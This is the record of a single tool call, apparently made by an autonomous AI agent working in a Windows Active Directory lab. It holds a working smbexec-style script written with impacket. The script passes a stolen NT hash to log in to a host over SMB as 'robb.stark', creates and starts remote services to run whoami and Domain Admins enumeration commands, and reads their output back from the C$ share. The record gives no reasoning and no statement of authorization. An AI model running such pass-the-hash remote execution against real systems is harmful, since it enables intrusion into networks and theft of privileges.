# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 240 python3 - \u003c\u003c'PY'\nimport time, traceback\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.dcerpc.v5 import transport, scmr\n\nNT=\"831486ac7f26860c9e2f51ac91e1a07a\"\nIP=\"192.168.56.11\"\n\ndef run(cmd, outfile, svcname):\n    s=SMBConnection(IP,IP,sess_port=445,timeout=20); s.login(\"robb.stark\",\"\",\"NORTH\",\"\",unhexlify(NT))\n    rpctransport=transport.SMBTransport(IP, 445, r'\\svcctl', smb_connection=s)\n    dce=rpctransport.get_dce_rpc(); dce.connect(); dce.bind(scmr.MSRPC_UUID_SCMR)\n    scHandle=scmr.hROpenSCManagerW(dce)['lpScHandle']\n    binpath='cmd.exe /Q /c \"%s \u003e C:\\\\Windows\\\\Temp\\\\%s 2\u003e\u00261\"' % (cmd, outfile)\n    try:\n        svcHandle=scmr.hRCreateServiceW(dce, scHandle, svcname, svcname, lpBinaryPathName=binpath, dwStartType=scmr.SERVICE_DEMAND_START)['lpServiceHandle']\n        scmr.hRStartServiceW(dce, svcHandle)\n        time.sleep(4)\n        try: scmr.hRDeleteService(dce, svcHandle)\n        except Exception: pass\n    except Exception as e:\n        print(\"[svc err]\", type(e).__name__, str(e)[:120], flush=True)\n    time.sleep(1)\n    data=b\"\"\n    def cb(d):\n        nonlocal data\n        data+=d\n    try:\n        s.getFile(\"C$\", \"Windows\\\\Temp\\\\%s\"%outfile, cb)\n    except Exception as e:\n        print(\"[read err]\", repr(e)[:100], flush=True)\n    s.close()\n    return data.decode(\"utf-8\",\"replace\")\n\nprint(\"=== whoami on WINTERFELL ===\", flush=True)\nprint(run('whoami \u0026 hostname \u0026 whoami /groups | findstr /i \"Domain Admins Administrators\"', 'o1.txt', 'goadexec1'), flush=True)\nprint(\"=== Domain Admins group ===\", flush=True)\nprint(run('net group \"Domain Admins\" /domain', 'o2.txt', 'goadexec2'), flush=True)\nprint(\"=== local Administrators ===\", flush=True)\nprint(run('net localgroup Administrators', 'o3.txt', 'goadexec3'), flush=True)\nPY","timeout":300},"identifier":"smbexec_svcctl_dc11"}
```

